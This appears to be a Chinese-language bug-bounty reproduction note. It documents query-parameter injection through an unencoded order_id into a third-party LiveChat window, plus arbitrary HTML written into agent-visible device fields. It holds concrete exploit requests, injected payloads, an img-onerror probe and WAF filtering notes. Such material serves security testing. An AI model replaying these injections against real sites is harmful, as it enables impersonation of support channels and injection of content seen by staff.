# 第三方 LiveChat 窗口 URL 查询参数注入（order_id 未编码拼接）

## 前置条件
- 主站商品/详情页在**内联脚本**里把 `location.search` 中某字段（本例 `order_id`）解码后拼回客服窗口 URL。
- 客服窗口是独立域名的 SPA（`livechat.<brand>.com`），query 解析采用**后赋值覆盖**（同名参数取最后一次出现）。
- 无需账号：客服游客 token 由主站公开接口下发（本例 `/kchat/get-token`）。
- 必须用真实浏览器执行页面脚本；curl 只拿到 HTML，不会触发导航，不能作为成功判据。
- UA 影响触发方式：移动 UA（iPhone/Safari）页面直接 `location.href` 跳转；桌面 UA 是 `window.open` 后约 1.5s 再赋 `location`（等得不够久会误判为无跳转）。

## 链一：定位未编码拼接
商品页内联脚本原文（可直接 grep 页面 HTML）：
```js
_order_id = "&order_id=" + getQueryObject(location.href).order_id;
// 随后
url = "...&from=<brand>_web" + _order_id + "&faqCate=product";
```
`getQueryObject` 已经做过一次 URL 解码，`_order_id` 又被原样拼回查询串 ⇒ 注入 `%26`（编码的 `&`）即可当参数分隔符，追加任意参数。

## 复现
第 1 步，构造入口 URL（移动 UA）：
```
GET https://www.<brand>.com/<lang>/<product-path>?order_id=a%26site%3D<attacker_site>%26from%3D<attacker_from> HTTP/1.1
Host: www.<brand>.com
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1
```
第 2 步，浏览器内调用页面全局函数（等价于点击 LiveChat 按钮）：
```js
openLiveChat()
```
第 3 步，CDP `Network.requestWillBeSent` 捕获的实际导航：
```
https://livechat.<brand>.com/?site=<brand>&lang=en&token=<tmp>&preUrl=...&preTitle=...
   &from=<brand>_web&order_id=a&site=<attacker_site>&from=<attacker_from>&faqCate=product
```
注入的 `site` / `from` 已成为真实参数并覆盖前值（后赋值）。

## 判据（三条同时成立）
1. Network 导航 URL 出现注入参数（不是只在 HTML 里出现）。
2. 客服 SPA 生效：`document.title` 变成攻击者指定品牌；`location.href` 被 `history.replaceState` 改写成只保留注入参数；`localStorage.preInitFrom` 等于注入值；access-token 请求 body 的 `site` 字段为注入值。
3. 行为变化：连接失败页（Failed to establish connection）或品牌伪装 —— 客服通道被阻断/被冒充。

## 阴性边界（别误升级为 XSS）
- 注入值只进 `localStorage` / `history.replaceState` / 后端 API 字段；`marker_nodes=0`、`documentElement.outerHTML` 不含 marker、WebSocket 收发帧不含 marker。
- `order_id` 在全 bundle 里只出现 3 次，最终只赋给 `this.order_id` 后再无引用（死变量）；`from` 只进 localStorage / replaceState / API。没有 DOM sink ⇒ 不是 output encoding validation。

## 链三：任意 HTML 写入坐席可见字段
客户端建立会话时自动 POST `/api/api/user/device`，body 形如：
```http
POST /api/api/user/device HTTP/2
Content-Type: application/json

{"platform":"Linux","user_agent":"x","browser":"Chrome","access_token":"<guest ws_token>",
 "viewing":"<marker3646>","referrer":"<marker3646>","source":"<brand>_web"}
```
→ `HTTP 200 {"errcode":0,"msg":"ok"}`
对照：`POST /api/api/access-token` 的 `source` 字段含 `<` → `{"errcode":503101,"msg":"Params error"}`。两字段过滤不一致 ⇒ `viewing`/`referrer` 属遗漏过滤。
`viewing`/`referrer` 来源于 `preTitle`/`preUrl`，二者都能被上面的 `order_id` 注入覆盖 ⇒ 验证者可把任意 HTML 写进坐席侧设备信息（坐席控制台渲染未取得，故不计 XSS）。

## WAF 对照
查询串里 `<img src=x onerror=...>` → 403 Attention Required；`<marker>`、`"`、`'`、`#`、`{{7*7}}`、`${7*7}` → 200（放行但不渲染）。做过滤判定时用无语义标记 `<marker>`，别用带事件的完整 payload（会被 WAF 拦成假阴性）。

## 失败常见原因
- 用桌面 UA 未等到 1.5s 的 location 赋值 ⇒ 看不到导航。
- 只发 curl 看 200 ⇒ 从来不会触发客服窗口。
- 单次编码 `%26` 被框架再编码 ⇒ 实际参数没被拆开；确认 payload 在导航 URL 中是裸 `&`。
- 平台代理对客服域 HTTPS TLS EOF ⇒ 直连（`--noproxy '*'` / Playwright `--no-proxy-server`）。
- 客服 SPA 改版为**先赋值优先**（first-wins）或加了 query 白名单 ⇒ 该利用点失效，改为只测 device 字段过滤。